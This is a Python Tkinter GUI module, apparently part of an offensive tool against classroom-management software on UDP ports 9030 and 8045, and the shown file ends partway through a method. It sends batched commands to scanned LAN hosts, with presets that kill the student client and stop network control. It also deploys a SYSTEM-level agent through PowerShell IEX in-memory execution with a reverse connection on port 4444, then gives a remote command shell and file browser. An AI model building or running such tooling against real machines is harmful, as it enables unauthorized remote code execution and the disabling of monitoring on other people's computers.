# -*- coding: utf-8 -*-
"""网络页签：9030（命令 + Agent）、8045、ARP。"""
from __future__ import annotations

import json
import os
import threading
import time
import tkinter as tk
from tkinter import filedialog, ttk

from ..catalog import lisshelper8045 as L
from ..catalog import mmpc9030 as M
from ..core import net as NET
from ..services import arp as ARP
from ..services import lisshelper as LS
from ..services import agent_py as AP
from ..services import mmpc9030 as S
from .scan_dialog import ScanDialog
from .widgets import CommandTable, FormBuilder, LogPanel, labeled_entry, trim_text


def _norm_remote(path):
    """规范化 Windows 远端路径（R34）。

    统一反斜杠、折叠重复分隔符（保留 UNC 前导 \\）、盘符根补回尾部反斜杠。
    远端默认值此前写成 r"C:\\Windows"（实际是两个反斜杠），↑ 会算出畸形路径。
    """
    p = (path or "").strip().replace("/", "\\")
    if not p:
        return p
    unc = p.startswith("\\\\")
    if unc:
        p = p[2:]
    while "\\\\" in p:
        p = p.replace("\\\\", "\\")
    p = p.rstrip("\\")
    if not p:
        p = "\\"
    if unc:
        return "\\\\" + p
    if len(p) == 2 and p[1] == ":":
        return p + "\\"
    return p


def _stop_with_timeout(label, fn, log, timeout=2.0):
    """在子线程里关服务并限时等待，结果回主线程写日志（R36）。

    退出时既不能冻结界面，也要尽量把 listener / HTTP 服务端关干净；
    session.stop() 内部按 0.5s 轮询，串行关多个服务可能超过 1 秒。
    """
    err = []

    def run():
        try:
            fn()
        except Exception as exc:
            err.append(exc)

    thread = threading.Thread(target=run, name="shutdown-" + label, daemon=True)
    thread.start()
    thread.join(timeout)
    if thread.is_alive():
        if log is not None:
            log.log("%s 超过 %.1fs 未关闭，已放弃等待" % (label, timeout), "warn")
        return False
    if err:
        if log is not None:
            log.log("%s 关闭失败: %s" % (label, err[0]), "err")
        return False
    return True


class UdpBatchTab(ttk.Frame):
    """9030 / 8045 共用的三栏 UDP 页（R54）。

    三栏：左「目标/批量 + 并发 + 命令表」、中「[子类额外区] 参数 → 报文正文 → 大小」、
    右「发送报文 → 日志」。

    构造参数：
      port        目标 UDP 端口（9030 / 8045）
      catalog     命令目录模块（COMMANDS / get()）
      payload_api 报文三件套模块（build_payload / serialize / check_payload / send_one / send_many）
      kind_label  文案里的端口标识（"9030" / "8045"）

    子类只实现差异 UI 钩子（默认均为空）：
      _build_center_extra(mid, row) -> 占用的行数（9030 的「预设组合」区域）
      _build_preset_area(parent)    -> 发送区下方的额外按钮（8045 的探针按钮）
    """

    def __init__(self, parent, app, port, catalog, payload_api, kind_label):
        # 内边距由基类统一给（原来是各页签自己写的 padding=4）
        ttk.Frame.__init__(self, parent, padding=4)
        self.app = app
        self.port = int(port)
        self.catalog = catalog
        self.api = payload_api
        self.kind_label = str(kind_label)
        self.timeout = 1.5
        self.scan_mode = "udp%s" % self.kind_label
        self.current = None
        self.form = None
        self._batch_t0 = None
        self._build()

    # ================= 构建 =================
    def _build(self):
        # 目标与批量合并成一个输入框：单发取第一个目标，批量发全部。
        # v_batch / v_host 都指向同一个变量，保持旧代码与 gui_smoke 里的引用可用。
        self.v_target = tk.StringVar(value="127.0.0.1")
        self.v_batch = self.v_target
        self.v_host = self.v_target
        self.v_workers = tk.StringVar(value="16")
        self.v_auth = tk.BooleanVar(value=False)
        self.v_want = tk.BooleanVar(value=True)

        left = ttk.Frame(self)
        left.grid(row=0, column=0, sticky="nsw", padx=(0, 6))
        ttk.Label(left, text="目标/批量").grid(row=0, column=0, sticky="w", padx=(0, 6), pady=2)
        self.e_target = ttk.Entry(left, textvariable=self.v_target, width=24)
        self.e_target.grid(row=0, column=1, sticky="we", pady=2)
        ttk.Button(left, text="扫描局域网…", command=self.scan_lan).grid(
            row=0, column=2, sticky="w", padx=(4, 0))

        ttk.Label(left, text="批量并发").grid(row=1, column=0, sticky="w", padx=(0, 6), pady=2)
        self.e_workers = ttk.Entry(left, textvariable=self.v_workers, width=6)
        self.e_workers.grid(row=1, column=1, sticky="w", pady=2)
        ttk.Checkbutton(left, text="已获授权", variable=self.v_auth).grid(
            row=1, column=2, sticky="w", padx=(4, 0))

        self.lbl_batch = ttk.Label(left, text="", foreground="#666666")
        self.lbl_batch.grid(row=2, column=0, columnspan=3, sticky="w")
        self.table = CommandTable(
            left, [(c["type"], c["desc"], c["risk"]) for c in self.catalog.COMMANDS],
            on_select=self._select_cmd)
        self.table.grid(row=3, column=0, columnspan=3, sticky="nsew", pady=4)
        left.rowconfigure(3, weight=1)
        left.columnconfigure(1, weight=1)
        self.v_target.trace_add("write", lambda *_a: self._update_batch_hint())

        mid = ttk.Frame(self)
        mid.grid(row=0, column=1, sticky="nsew", padx=(0, 6))
        mid.columnconfigure(0, weight=1)
        form_row = self._build_center_extra(mid, 0) or 0

        self.form_holder = ttk.LabelFrame(mid, text="参数", padding=6)
        self.form_holder.grid(row=form_row, column=0, sticky="we",
                              pady=(6, 0) if form_row else 0)

        body_box = ttk.LabelFrame(mid, text="报文正文", padding=4)
        body_box.grid(row=form_row + 1, column=0, sticky="nsew", pady=(6, 0))
        body_box.rowconfigure(0, weight=1)
        body_box.columnconfigure(0, weight=1)
        mid.rowconfigure(form_row + 1, weight=1)
        self.preview = tk.Text(body_box, height=10, wrap="word", font=("Consolas", 9))
        self.preview.grid(row=0, column=0, sticky="nsew")
        # 9030 页历史上叫 v_preview（gui_smoke 依赖），两个名字指向同一个控件
        self.v_preview = self.preview
        self.lbl_size = ttk.Label(mid, text="", foreground="#666666")
        self.lbl_size.grid(row=form_row + 2, column=0, sticky="w", pady=(2, 0))

        right = ttk.Frame(self)
        right.grid(row=0, column=2, sticky="nsew")
        right.columnconfigure(0, weight=1)
        right.rowconfigure(1, weight=1)

        send_box = ttk.LabelFrame(right, text="发送报文", padding=4)
        send_box.grid(row=0, column=0, sticky="we")
        line1 = ttk.Frame(send_box)
        line1.pack(fill="x")
        ttk.Button(line1, text="发送", command=self.send_current).pack(side="left")
        ttk.Button(line1, text="发送到批量", command=self.send_batch).pack(side="left", padx=4)
        ttk.Checkbutton(line1, text="等待回包", variable=self.v_want).pack(side="left", padx=6)
        self._build_preset_area(send_box)

        log_box = ttk.LabelFrame(right, text="日志", padding=4)
        log_box.grid(row=1, column=0, sticky="nsew", pady=(6, 0))
        log_box.rowconfigure(0, weight=1)
        log_box.columnconfigure(0, weight=1)
        self.log = LogPanel(log_box, height=18)
        self.log.grid(row=0, column=0, sticky="nsew")
        ttk.Button(log_box, text="清空", command=self.log.clear).grid(
            row=1, column=0, sticky="e", pady=(2, 0))

        self.rowconfigure(0, weight=1)
        self.columnconfigure(1, weight=1)
        self.columnconfigure(2, weight=1)
        self._select_cmd(self.catalog.COMMANDS[0]["type"])
        self._update_batch_hint()

    # ---- 子类差异钩子 --------------------------------------------------
    def _build_center_extra(self, mid, row):
        """中间栏顶部额外区域；返回占用的行数（默认 0）。"""
        return 0

    def _build_preset_area(self, parent):
        """发送区下方的额外按钮行（默认无）。"""
        return None

    # ---- 目标解析 ------------------------------------------------------
    def _targets(self):
        """解析「目标/批量」输入框里的全部目标。"""
        return NET.parse_targets(self.v_target.get().strip())

    def _batch_targets(self):
        return self._targets()

    def _batch_workers(self):
        try:
            return max(1, min(128, int(self.v_workers.get())))
        except (AttributeError, ValueError):
            return 16

    def _update_batch_hint(self):
        try:
            targets = self._batch_targets()
            if len(targets) <= 1:
                text = "将发送到 1 个目标（单发）"
            else:
                text = "共 %d 个目标：单发只发第一个，批量全发，并发 %d" % (
                    len(targets), self._batch_workers())
            if any(":" in t for t in targets):
                text += "（只填主机/IP，端口固定 %d）" % self.port
            self.lbl_batch.config(text=text)
        except Exception as exc:
            self.lbl_batch.config(text="目标解析失败: %s" % exc)

    def _first_target(self, who):
        """单发/探针取第一个目标；多个目标时提示改用批量。"""
        try:
            targets = self._targets()
        except Exception as exc:
            self.log.log("目标解析失败: %s" % exc, "err")
            return None
        if not targets:
            self.log.log("请先填写目标 IP", "err")
            return None
        if len(targets) > 1:
            self.log.log("已填 %d 个目标，%s只针对第一个 %s（全部发送请用「发送到批量」）" % (
                len(targets), who, targets[0]), "warn")
        return targets[0]

    def scan_lan(self):
        def use(hosts):
            if not hosts:
                return
            self.v_target.set(", ".join(hosts))
            self.log.log("扫描选中 %d 台，已填入「目标/批量」" % len(hosts), "done")
        ScanDialog(self.winfo_toplevel(), use,
                   title="扫描局域网 → %s 批量" % self.kind_label,
                   defaults={"mode": self.scan_mode})

    # ---- 命令选择与预览 ------------------------------------------------
    def _select_cmd(self, type_name):
        """按命令目录重建参数表单（C2：字段按 type 渲染，兼容旧四元组）。"""
        cmd = self.catalog.get(type_name) or self.catalog.COMMANDS[0]
        for w in self.form_holder.winfo_children():
            w.destroy()
        self.form = FormBuilder(self.form_holder, cmd.get("fields") or [])
        self.form.pack(fill="x")
        self.current = cmd
        for var in self.form.vars.values():
            var.trace_add("write", lambda *_a: self._refresh_preview())
        self._refresh_preview()

    def _select(self, type_name):
        """旧名保留：8045 页与外部脚本曾用 _select。"""
        self._select_cmd(type_name)

    def _current_obj(self):
        if self.form is None:
            raise ValueError("未选择命令")
        return self.api.build_payload(self.current, self.form.get())

    def _refresh_preview(self):
        try:
            obj = self._current_obj()
            self.preview.delete("1.0", "end")
            self.preview.insert("1.0", json.dumps(obj, ensure_ascii=False, indent=2))
            ok, size, msg = self.api.check_payload(obj)
            limit = getattr(self.api, "MAX_PAYLOAD", 0)
            self.lbl_size.config(
                text="%d / %d 字节 %s" % (size, limit, "" if ok else msg),
                foreground="#1e7b34" if ok else "#b00020")
        except Exception as exc:
            self.lbl_size.config(text=str(exc), foreground="#b00020")

    def _preview(self):
        """旧名保留：8045 页外部引用。"""
        self._refresh_preview()

    # ---- 发送 ----------------------------------------------------------
    def _guard(self, risk):
        if risk in ("高", "极高") and not self.v_auth.get():
            self.log.log("高危命令需勾选「已获授权」", "err")
            return False
        return True

    def _want_reply(self):
        return bool(self.v_want.get()) and bool(self.current.get("replies"))

    def _do_send(self, host):
        obj = self._current_obj()
        ok, _size, msg = self.api.check_payload(obj)
        if not ok:
            self.log.log(msg, "err")
            return
        want = self._want_reply()
        label = self.current["type"]

        # 网络 I/O 一律放到后台线程：绝不在 Tk 主线程里等超时（否则界面会假死）
        def work():
            return self.api.send_one(host, self.port, obj, timeout=self.timeout,
                                     want_reply=want, drain=False)

        def done(res):
            if res["error"]:
                self.log.log("%s: %s" % (host, res["error"]), "err")
                return
            self.log.log("→ %s %s (%d B)" % (host, label, res["bytes"]), "done")
            for rep in res["replies"]:
                self.log.log("   ← %s %r" % (rep["from"], rep["text"]), "info")
            if want and not res["replies"]:
                self.log.log("   ← %s 无回包（超时）" % host, "warn")

        self.app.bg.submit(work, on_done=done,
                           on_error=lambda exc: self.log.log("发送失败: %s" % exc, "err"))

    def send_current(self):
        if not self._guard(self.current.get("risk")):
            return
        host = self._first_target("单发")
        if host is None:
            return
        self._do_send(host)

    def send(self):
        """旧名保留：8045 页用「发送」。"""
        self.send_current()

    def send_batch(self):
        if not self._guard(self.current.get("risk")):
            return
        try:
            obj = self._current_obj()
        except Exception as exc:
            self.log.log(str(exc), "err")
            return
        targets = self._batch_targets()
        if not targets:
            self.log.log("没有目标", "err")
            return
        want = self._want_reply()
        workers = self._batch_workers()
        self._batch_t0 = time.time()
        self.log.log("批量发送：%d 个目标，并发 %d" % (len(targets), workers), "info")

        def work():
            # 两个服务的 send_many 都接受关键字参数（9030 的 obj 在第 2 位、8045 在第 3 位）
            return self.api.send_many(targets=targets, obj=obj, port=self.port,
                                      timeout=self.timeout, want_reply=want,
                                      workers=workers, drain=False)
        self.app.bg.submit(
            work,
            on_done=lambda rows: self._after_batch(rows, want),
            on_error=lambda exc: self.log.log("批量发送失败: %s" % exc, "err"))

    def _after_batch(self, rows, want):
        ok = fail = replies = 0
        for host, res in rows:
            if res["error"]:
                fail += 1
                self.log.log("→ %s 失败: %s" % (host, res["error"]), "err")
                continue
            ok += 1
            self.log.log("→ %s %s (%d B)" % (host, self.current["type"], res["bytes"]), "done")
            for rep in res["replies"]:
                replies += 1
                self.log.log("   ← %s %r" % (rep["from"], rep["text"]), "info")
            if want and not res["replies"]:
                self.log.log("   ← %s 无回包（超时）" % host, "warn")
        cost = ""
        if getattr(self, "_batch_t0", None):
            cost = "，耗时 %.1f s" % (time.time() - self._batch_t0)
            self._batch_t0 = None
        self.log.log("批量完成: %d 个目标，成功 %d，失败 %d，回包 %d%s" % (
            len(rows), ok, fail, replies, cost), "done" if not fail else "warn")

    def shutdown(self):
        """退出钩子（R36）：本页只有一次性发送任务，没有长驻服务/线程。"""
        return None


class _Mmpc9030Pane(UdpBatchTab):
    """9030 命令页：共用三栏 + 「预设组合」区域（R54 之前是 Mmpc9030Tab 的一部分）。"""

    PRESET_LABELS = (("probe", "安全探测"), ("exit-student", "学生端退出"),
                     ("restore", "恢复守护"), ("verify-system", "SYSTEM 验证"),
                     ("stop-net-control", "停止网络管控"))

    def __init__(self, parent, app):
        # 预设运行状态要先于基类 _build（子类钩子会被基类构造过程调用）
        self._preset_busy = False
        self._preset_stop = threading.Event()
        self._preset_t0 = None
        # 端口来自服务层（catalog 只有命令目录，没有 UDP_PORT）；
        # 预设执行走 S.run_preset_many(port=S.UDP_PORT)，仍与旧行为一致。
        UdpBatchTab.__init__(self, parent, app, port=S.UDP_PORT,
                             catalog=M, payload_api=S, kind_label="9030")
        self.timeout = 1.5

    def _build_center_extra(self, mid, row):
        """预设组合置顶：一键组合优先于单条参数。返回占用的行数。"""
        preset_box = ttk.LabelFrame(mid, text="预设组合", padding=4)
        preset_box.grid(row=row, column=0, sticky="we")
        self.preset_buttons = {}
        for i, (key, label) in enumerate(self.PRESET_LABELS):
            btn = ttk.Button(preset_box, text=label,
                             command=lambda k=key: self.run_preset(k))
            btn.grid(row=i // 3, column=i % 3, sticky="we", padx=2, pady=1)
            self.preset_buttons[key] = btn
        self.btn_preset_stop = ttk.Button(preset_box, text="停止预设",
                                          command=self.stop_preset, state="disabled")
        self.btn_preset_stop.grid(row=1, column=2, sticky="we", padx=2, pady=1)
        for col in range(3):
            preset_box.columnconfigure(col, weight=1)
        return 1

    def shutdown(self):
        """退出钩子（R36）：通知预设组合的循环停下。"""
        self._preset_stop.set()
        UdpBatchTab.shutdown(self)

    # ---- 预设组合 ------------------------------------------------------
    def run_preset(self, key):
        preset = M.preset(key)
        if preset is None:
            self.log.log("未知预设: %s" % key, "err")
            return
        if self._preset_busy:
            self.log.log("上一组预设仍在执行，请先等待或点“停止预设”", "warn")
            return
        if not self._guard(preset.get("risk", "中")):
            return
        if preset.get("confirm") and not self.app.confirm(preset["confirm"]):
            return
        targets = self._batch_targets()
        if not targets:
            self.log.log("没有目标（填写上方目标或批量）", "err")
            return
        self._preset_busy = True
        self._preset_stop.clear()
        for b in self.preset_buttons.values():
            b.state(["disabled"])
        self.btn_preset_stop.state(["!disabled"])
        self.log.log("预设「%s」开始：%d 个目标，%d 个步骤" % (
            preset["name"], len(targets), len(preset["steps"])), "head")

        workers = self._batch_workers()
        nsteps = len(preset["steps"])
        self._preset_t0 = time.time()
        self.log.log("并发 %d（同机步骤仍严格按序）" % workers, "info")

        def work():
            return S.run_preset_many(
                preset, targets, port=S.UDP_PORT, timeout=1.5, workers=workers,
                stop_event=self._preset_stop,
                on_step=lambda host, idx, step, res:
                self._preset_step(host, idx, nsteps, step, res),
                on_progress=lambda d, t: self._preset_progress(preset, d, t))
        self.app.bg.submit(work, on_done=lambda out: self._preset_done(preset, out),
                           on_error=lambda exc: self._preset_error(exc))

    def _preset_progress(self, preset, done, total):
        def show():
            try:
                self.lbl_batch.config(text="预设「%s」已完成 %d/%d 台" % (
                    preset["name"], done, total))
            except Exception:
                pass
        self.app.bg.post(show)

    def _preset_step(self, host, idx, n, step, res):
        head = "  → %s [%d/%d] %s" % (host, idx + 1, n, step["type"])
        if res["error"]:
            self.app.bg.post(lambda: self.log.log(head + "  失败: " + res["error"], "err"))
            return
        self.app.bg.post(lambda: self.log.log(head, "info"))
        for rep in res["replies"]:
            text = "     ← %s %r" % (rep["from"], rep["text"])
            self.app.bg.post(lambda t=text: self.log.log(t, "done"))

    def _preset_done(self, preset, out):
        stopped = self._preset_stop.is_set()
        self._preset_busy = False
        self._preset_stop.clear()
        for b in self.preset_buttons.values():
            b.state(["!disabled"])
        self.btn_preset_stop.state(["disabled"])
        hosts = len(out)
        steps = sum(len(rows) for _h, rows in out)
        fails = sum(1 for _h, rows in out for _s, r in rows if r["error"])
        cost = ""
        if getattr(self, "_preset_t0", None):
            cost = "，耗时 %.1f s" % (time.time() - self._preset_t0)
            self._preset_t0 = None
        self.log.log("预设「%s」完成：%d 台，%d 条报文，失败 %d%s%s" % (
            preset["name"], hosts, steps, fails, cost,
            "（已停止）" if stopped else ""),
            "done" if not fails else "warn")

    def _preset_error(self, exc):
        self._preset_busy = False
        for b in self.preset_buttons.values():
            b.state(["!disabled"])
        self.btn_preset_stop.state(["disabled"])
        self.log.log("预设执行失败: %s" % exc, "err")

    def stop_preset(self):
        self._preset_stop.set()
        self.log.log("已请求停止预设…", "warn")


class Mmpc9030Tab(ttk.Frame):
    """9030 页：命令页（共用 UdpBatchTab）+ SYSTEM Agent 页。

    命令页由 _Mmpc9030Pane 承载（它需要继承 UdpBatchTab 才能复用三栏布局）；本类
    负责装 Notebook、Agent 页，并把命令页的公开属性/方法别名到这一层——旧代码与
    gui_smoke 都直接用 app.mmpc.v_target / app.mmpc._select_cmd 这种路径访问。
    """

    _ALIAS_ATTRS = ("v_target", "v_batch", "v_host", "e_target", "v_workers",
                    "e_workers", "v_auth", "lbl_batch", "table", "form_holder",
                    "preview", "v_preview", "lbl_size", "log",
                    "preset_buttons", "btn_preset_stop")
    _ALIAS_METHODS = ("_select_cmd", "_select", "_refresh_preview", "_preview",
                      "_targets", "_batch_targets", "_batch_workers", "_guard",
                      "_update_batch_hint", "_first_target", "_current_obj",
                      "send_current", "send", "send_batch", "scan_lan",
                      "run_preset", "stop_preset")

    def __init__(self, parent, app):
        ttk.Frame.__init__(self, parent, padding=4)
        self.app = app
        self.agent = None
        self.session = None
        self.nb = ttk.Notebook(self)
        self.nb.pack(fill="both", expand=True)
        # 命令页的 padding 由 UdpBatchTab 自己给，这里不再叠加
        self.cmd_tab = ttk.Frame(self.nb)
        self.agent_tab = ttk.Frame(self.nb, padding=4)
        self.nb.add(self.cmd_tab, text="9030 命令")
        self.nb.add(self.agent_tab, text="SYSTEM Agent")
        self.pane = _Mmpc9030Pane(self.cmd_tab, app)
        self.pane.pack(fill="both", expand=True)
        self._alias_pane()
        self._build_agent()

    def _alias_pane(self):
        """把命令页的属性/方法挂到本层（属性表驱动，不做 hasattr 探测）。"""
        for name in self._ALIAS_ATTRS:
            setattr(self, name, getattr(self.pane, name))
        for name in self._ALIAS_METHODS:
            setattr(self, name, getattr(self.pane, name))

    @property
    def form(self):
        """当前命令的表单容器（每次选命令都会重建，所以用属性代理）。"""
        return self.pane.form

    @property
    def current(self):
        """当前命令（同上，随选择变化）。"""
        return self.pane.current


    # ================= Agent 页 =================
    AGENT_PRESETS = (
        ("whoami · 当前身份", "whoami"),
        ("hostname · 主机名", "hostname"),
        ("ipconfig · 网络配置", "ipconfig /all"),
        ("systeminfo · 系统信息", "systeminfo"),
        ("ver · 系统版本", "ver"),
        ("tasklist · 进程列表", "tasklist"),
        ("netstat · 监听端口", "netstat -ano | findstr LISTENING"),
        ("query user · 登录用户", "query user"),
        ("sc · 运行中的服务", "sc query state= running"),
        ("netsh · 防火墙状态", "netsh advfirewall show allprofiles state"),
        ("sc oenetlimit · 网络管控服务", "sc query oenetlimit"),
        ("tasklist · 学生端进程", "tasklist | findstr /I \"Student MMPC MultiClient MultiCast\""),
    )

    def _build_agent(self):
        root = self.agent_tab
        self.agent = None
        self.session = None
        self._deploying = False
        self._hist = []
        self._hist_pos = 0
        self._entries = {}
        self._cur_path = ""
        self._watch_stop = threading.Event()
        self._xfer_busy = False
        self._closing = False      # R37：断开/退出进行中，阻止重入
        self._cancelled = False    # R37：投放途中被取消（由 _deploy_sent 回收会话）

        # ---- 投放与连接 ----
        top = ttk.LabelFrame(root, text="投放与连接", padding=6)
        top.grid(row=0, column=0, sticky="we")
        # 「目标/批量」可能是列表，Agent 页初值只取第一个
        try:
            _ahost0 = (self._targets() or [""])[0]
        except Exception:
            _ahost0 = ""
        self.v_ahost = tk.StringVar(value=_ahost0)
        labeled_entry(top, "目标", self.v_ahost, width=16, row=0)
        self.btn_deploy = ttk.Button(top, text="投放 Agent", command=self.deploy)
        self.btn_deploy.grid(row=0, column=2, padx=(6, 2))
        self.btn_cancel = ttk.Button(top, text="取消", width=6, command=self.cancel_deploy,
                                     state="disabled")
        self.btn_cancel.grid(row=0, column=3, padx=2)
        self.btn_bye = ttk.Button(top, text="断开", width=6, command=self.disconnect,
                                  state="disabled")
        self.btn_bye.grid(row=0, column=4, padx=2)
        self.lbl_state = ttk.Label(top, text="● 未连接", foreground="#666666")
        self.lbl_state.grid(row=0, column=5, padx=(10, 4))
        ttk.Checkbutton(top, text="已获授权", variable=self.v_auth).grid(
            row=0, column=6, padx=(4, 0))

        adv = ttk.Frame(top)
        adv.grid(row=1, column=0, columnspan=7, sticky="we", pady=(4, 0))
        self.v_auto_port = tk.BooleanVar(value=True)
        ttk.Checkbutton(adv, text="自动端口", variable=self.v_auto_port,
                        command=self._toggle_ports).grid(row=0, column=0, sticky="w")
        self.v_http = tk.StringVar(value="8080")
        self.v_rev = tk.StringVar(value="4444")
        self.v_wait = tk.StringVar(value="120")
        # R55：「回传端口」(exfil) 是幽灵功能——Agent 脚本与 AgentSession 都没用它，
        # 输入框与端口展示一并删除，只留脚本端口/反连端口。
        ttk.Label(adv, text="脚本HTTP").grid(row=0, column=1, padx=(8, 2))
        self.e_http = ttk.Entry(adv, textvariable=self.v_http, width=6)
        self.e_http.grid(row=0, column=2)
        ttk.Label(adv, text="反连").grid(row=0, column=3, padx=(8, 2))
        self.e_rev = ttk.Entry(adv, textvariable=self.v_rev, width=6)
        self.e_rev.grid(row=0, column=4)
        ttk.Label(adv, text="等待(秒)").grid(row=0, column=5, padx=(8, 2))
        self.e_wait = ttk.Entry(adv, textvariable=self.v_wait, width=5)
        self.e_wait.grid(row=0, column=6)
        self.lbl_ports = ttk.Label(adv, text="端口: 自动挑选", foreground="#666666")
        self.lbl_ports.grid(row=0, column=7, padx=(10, 0))

        ttk.Label(adv, text="目标端模式").grid(row=2, column=0, sticky="w", pady=(4, 0))
        self.v_mode = tk.StringVar(value="PowerShell")
        self.cb_mode = ttk.Combobox(adv, textvariable=self.v_mode,
                                    values=["PowerShell", "Python"],
                                    state="readonly", width=11)
        self.cb_mode.grid(row=2, column=1, columnspan=2, sticky="w", pady=(4, 0))
        self.cb_mode.bind("<<ComboboxSelected>>", self._mode_changed)
        ttk.Label(adv, text="解释器").grid(row=2, column=3, padx=(8, 2), pady=(4, 0))
        self.v_interp = tk.StringVar(value="auto")
        self.cb_interp = ttk.Combobox(adv, textvariable=self.v_interp,
                                      values=list(AP.PY_INTERPS), state="disabled",
                                      width=9)
        self.cb_interp.grid(row=2, column=4, sticky="w", pady=(4, 0))
        self.lbl_mode_hint = ttk.Label(
            adv, text="PowerShell：IEX 内存执行，兼容性最好",
            foreground="#666666")
        self.lbl_mode_hint.grid(row=2, column=5, columnspan=5,
                                sticky="w", padx=(8, 0), pady=(4, 0))
        self._toggle_ports()
        self._mode_changed()

        # ---- 三个子页 ----
        nb = ttk.Notebook(root)
        nb.grid(row=1, column=0, sticky="nsew", pady=(6, 0))
        self.agent_nb = nb
        self._build_agent_cmd(nb)
        self._build_agent_files(nb)
        self._build_agent_log(nb)

        self.prog = ttk.Progressbar(root, mode="determinate", maximum=100)
        self.prog.grid(row=2, column=0, sticky="we", pady=(4, 0))
        self.lbl_xfer = ttk.Label(root, text="", foreground="#666666")
        self.lbl_xfer.grid(row=3, column=0, sticky="w")
        root.rowconfigure(1, weight=1)
        root.columnconfigure(0, weight=1)

    def _mode_changed(self, _evt=None):
        py = self.v_mode.get() == "Python"
        self.cb_interp.configure(state="readonly" if py else "disabled")
        if py:
            self.lbl_mode_hint.config(
                text="Python：不依赖执行策略；auto 依次尝试 python / py -3 / python3")
        else:
            self.lbl_mode_hint.config(
                text="PowerShell：IEX 内存执行，兼容性最好")

    def _mode(self):
        return "python" if self.v_mode.get() == "Python" else "powershell"

    def _toggle_ports(self):
        state = "disabled" if self.v_auto_port.get() else "normal"
        for w in (self.e_http, self.e_rev):
            w.configure(state=state)

    # ---- 命令终端 ------------------------------------------------------
    def _build_agent_cmd(self, nb):
        f = ttk.Frame(nb, padding=4)
        nb.add(f, text="命令终端")
        bar = ttk.Frame(f)
        bar.grid(row=0, column=0, sticky="we")
        ttk.Label(bar, text="预设").grid(row=0, column=0, sticky="w")
        self.v_preset = tk.StringVar(value="")
        self.cb_preset = ttk.Combobox(bar, textvariable=self.v_preset,
                                      values=[p[0] for p in self.AGENT_PRESETS],
                                      state="readonly", width=26)
        self.cb_preset.grid(row=0, column=1, sticky="w", padx=(4, 8))
        self.cb_preset.bind("<<ComboboxSelected>>", self._preset_pick)
        ttk.Label(bar, text="命令").grid(row=0, column=2, sticky="w")
        self.v_cmd = tk.StringVar(value="whoami")
        self.e_cmd = ttk.Entry(bar, textvariable=self.v_cmd)
        self.e_cmd.grid(row=0, column=3, sticky="we", padx=4)
        self.e_cmd.bind("<Return>", lambda _e: self._exec())
        self.e_cmd.bind("<Up>", self._hist_up)
        self.e_cmd.bind("<Down>", self._hist_down)
        ttk.Button(bar, text="执行", width=7, command=self._exec).grid(row=0, column=4)
        ttk.Button(bar, text="清空输出", width=9,
                   command=self._clear_out).grid(row=0, column=5, padx=(6, 0))
        ttk.Button(bar, text="复制", width=6,
                   command=self._copy_out).grid(row=0, column=6, padx=2)
        ttk.Button(bar, text="保存会话", width=9,
                   command=self._save_out).grid(row=0, column=7, padx=2)
        bar.columnconfigure(3, weight=1)
        ttk.Label(f, text="↑↓ 取历史，Enter 直接执行；命令按 cmd.exe 语法执行（不是 PowerShell），输出为追加模式。",
                  foreground="#666666").grid(row=1, column=0, sticky="w", pady=(2, 2))
        box = ttk.Frame(f)
        box.grid(row=2, column=0, sticky="nsew")
        # 命令终端用黑底终端配色（浅色文字 + 深色选区），与右侧浅色日志区分开
        self.out_text = tk.Text(box, height=14, wrap="word", font=("Consolas", 9),
                                background="#0c0c0c", foreground="#d4d4d4",
                                insertbackground="#ffffff",
                                selectbackground="#264f78", selectforeground="#ffffff",
                                borderwidth=0, highlightthickness=1,
                                highlightbackground="#3c3c3c", highlightcolor="#3c3c3c")
        self.out_text.tag_configure("prompt", foreground="#4ec9b0")   # "$ 命令" 回显
        self.out_text.tag_configure("err", foreground="#f48771")
        obar = ttk.Scrollbar(box, orient="vertical", command=self.out_text.yview)
        self.out_text.configure(yscrollcommand=obar.set)
        self.out_text.grid(row=0, column=0, sticky="nsew")
        obar.grid(row=0, column=1, sticky="ns")
        box.rowconfigure(0, weight=1)
        box.columnconfigure(0, weight=1)
        f.rowconfigure(2, weight=1)
        f.columnconfigure(0, weight=1)
        # R70：右键菜单的「清空」优先读显式注入的回调。终端嵌在 Notebook/Frame 第 6 层，
        # 靠祖先链猜方法名猜不到，菜单里会缺这一项。
        self.out_text._ctx_clear = self._clear_out

    def _preset_pick(self, _evt=None):
        name = self.v_preset.get()
        for label, cmd in self.AGENT_PRESETS:
            if label == name:
                self.v_cmd.set(cmd)
                self.e_cmd.focus_set()
                return

    def _hist_up(self, _evt=None):
        if not self._hist:
            return "break"
        self._hist_pos = max(0, self._hist_pos - 1)
        self.v_cmd.set(self._hist[self._hist_pos])
        return "break"

    def _hist_down(self, _evt=None):
        if not self._hist:
            return "break"
        self._hist_pos = min(len(self._hist), self._hist_pos + 1)
        self.v_cmd.set("" if self._hist_pos >= len(self._hist)
                       else self._hist[self._hist_pos])
        return "break"

    def _exec(self):
        if not self._need():
            return
        cmd = self.v_cmd.get().strip()
        if not cmd:
            return
        self._hist.append(cmd)
        self._hist_pos = len(self._hist)
        self._append_out("\n$ %s\n" % cmd, tag="prompt")
        agent = self.agent
        self._run(lambda: agent.exec_cmd(cmd), on_done=self._append_out)

    def _append_out(self, text, tag=None):
        if text is None:
            return
        if not isinstance(text, str):
            text = json.dumps(text, ensure_ascii=False, default=str)
        # Windows 侧输出是 CRLF，Tk 的 Text 会把 \r 画成小方块，先归一化
        if "\r" in text:
            text = text.replace("\r\n", "\n").replace("\r", "\n")
        tags = (tag,) if tag else ()
        self.out_text.insert("end", text, tags)
        if not text.endswith("\n"):
            self.out_text.insert("end", "\n", tags)
        # R35：终端是只追加控件，不裁剪会随使用时长无限膨胀（与 LogPanel 同一套逻辑）
        trim_text(self.out_text)
        self.out_text.see("end")

    def _clear_out(self):
        self.out_text.delete("1.0", "end")

    def _copy_out(self):
        text = self.out_text.get("1.0", "end").strip()
        self.clipboard_clear()
        self.clipboard_append(text)
        self._alog("已复制输出 %d 字符到剪贴板" % len(text), "info")

    def _save_out(self):
        path = filedialog.asksaveasfilename(defaultextension=".txt",
                                            initialfile="agent_session.txt",
                                            filetypes=[("文本", "*.txt"), ("全部", "*.*")])
        if not path:
            return
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(self.out_text.get("1.0", "end"))
        self._alog("会话已保存 %s" % path, "done")

    # ---- 文件浏览 ------------------------------------------------------
    def _build_agent_files(self, nb):
        f = ttk.Frame(nb, padding=4)
        nb.add(f, text="文件浏览")
        self.agent_files_tab = f
        bar = ttk.Frame(f)
        bar.grid(row=0, column=0, sticky="we")
        ttk.Label(bar, text="路径").grid(row=0, column=0, sticky="w")
